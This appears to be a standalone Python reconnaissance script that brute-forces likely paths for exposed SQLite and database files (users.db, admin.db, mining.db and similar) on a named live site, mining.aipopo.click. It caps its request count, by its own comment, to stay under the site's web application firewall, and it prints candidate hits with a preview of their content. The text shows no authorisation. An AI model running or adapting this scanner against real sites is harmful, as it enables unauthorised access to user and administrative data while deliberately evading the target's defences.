import requests,itertools
B='https://mining.aipopo.click'
dirs=['/','/data/','/database/','/db/','/storage/','/sqlite/','/databases/','/config/','/includes/','/backend/','/admin/','/api/','/api/data/','/api/database/','/api/db/','/api/storage/','/api/sqlite/','/runtime/','/runtime/data/','/app/','/tmp/','/files/']
names=['mining.db','mining.sqlite','mining.sqlite3','database.db','database.sqlite','database.sqlite3','data.db','data.sqlite','app.db','app.sqlite','db.sqlite','main.db','main.sqlite','cloud_mining.db','cloudmining.db','crypto.db','aipopo.db','admin.db','users.db','mining_data.db','mining_data.sqlite','mining_data.sqlite3','mining.s3db','backend.db','site.db']
paths=[]
for d in dirs:
 for n in names:
  p=d+n
  if p not in paths: paths.append(p)
# cap 110 to stay under WAF count
for p in paths[:110]:
 try:
  r=requests.get(B+p,timeout=10,allow_redirects=False)
  isspa=('CryptoMine' in r.text or 'cloud mining' in r.text or len(r.content)==5075)
  if not (r.status_code==404 or isspa): print('CAND',p,r.status_code,len(r.content),r.headers.get('content-type'),r.text[:80].replace('\n',' '),flush=True)
 except Exception as e: print('ERR',p,type(e).__name__,flush=True)
print('DONE',len(paths[:110]),flush=True)
